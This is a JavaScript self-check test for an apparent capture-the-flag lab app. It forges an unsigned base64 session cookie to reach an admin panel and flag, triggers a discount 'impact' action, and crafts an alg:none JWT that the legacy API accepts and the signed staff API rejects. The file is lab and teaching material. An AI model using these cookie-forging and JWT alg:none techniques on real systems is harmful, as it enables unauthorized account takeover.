// Self-check: unsigned cookie accepted -> admin via forged role; discount ->
// impact; alg:none works on the legacy API but NOT on the signed staff API.
import assert from "node:assert/strict";
import { createSurfServer } from "../app/server.js";

const FLAG = "RP{vice-surf_k1_selftest}";
const events = [];
const srv = createSurfServer({
  getFlag: () => FLAG,
  emitEvent: async (event, evidence) => (events.push({ event, evidence }), { ok: true, status: 200 }),
});
await new Promise((r) => srv.listen(0, "127.0.0.1", r));
const base = `http://127.0.0.1:${srv.address().port}`;
const req = (p, o = {}) => fetch(base + p, { redirect: "manual", ...o });
const b64 = (s) => Buffer.from(s).toString("base64");
const b64u = (s) => Buffer.from(s).toString("base64url");

try {
  assert.equal((await req("/health")).status, 200);

  const login = await req("/login", {
    method: "POST",
    headers: { "content-type": "application/x-www-form-urlencoded" },
    body: "email=rider%40example.vc&password=surf1986",
  });
  const cookie = login.headers.get("set-cookie").split(";")[0];
  const decoded = JSON.parse(Buffer.from(cookie.split("=")[1], "base64").toString());
  assert.deepEqual(decoded, { user: "rider@example.vc", role: "user" });

  // normal user: forbidden
  assert.equal((await req("/admin", { headers: { cookie } })).status, 403);
  assert.equal(events.length, 0);

  // forged cookie -> admin
  const forged = `session=${b64(JSON.stringify({ user: "rider@example.vc", role: "admin" }))}`;
  const admin = await req("/admin", { headers: { cookie: forged } });
  assert.equal(admin.status, 200);
  const adminHtml = await admin.text();
  assert.ok(adminHtml.includes(FLAG));
  assert.ok(!/eyJ[\w-]+\.[\w-]+\.[\w-]{20,}/.test(adminHtml), "panel must not leak a full valid JWT");

  // impact
  const act = await req("/admin/discount", {
    method: "POST",
    headers: { "content-type": "application/x-www-form-urlencoded", cookie: forged },
    body: "code=SURF100",
  });
  assert.equal(act.status, 302);
  assert.equal(events.filter((e) => e.event === "impact.proven").length, 1);

  // JWT variant: alg:none accepted on legacy API...
  const none = `${b64u(JSON.stringify({ alg: "none", typ: "JWT" }))}.${b64u(JSON.stringify({ sub: "export-service", role: "admin" }))}.`;
  const legacy = await req("/api/legacy/me", { headers: { authorization: `Bearer ${none}` } });
  assert.equal(legacy.status, 200);
  assert.equal((await legacy.json()).role, "admin");
  // ...but fails on the signed staff export (the lesson)
  assert.equal((await req("/api/staff/export", { headers: { authorization: `Bearer ${none}` } })).status, 401);
  const hs = `${b64u(JSON.stringify({ alg: "HS256", typ: "JWT" }))}.${b64u(JSON.stringify({ sub: "x", role: "admin" }))}.AAAA`;
  assert.equal((await req("/api/staff/export", { headers: { authorization: `Bearer ${hs}` } })).status, 401);

  console.log("OK: vice-surf self-check passed");
} finally {
  srv.close();
}
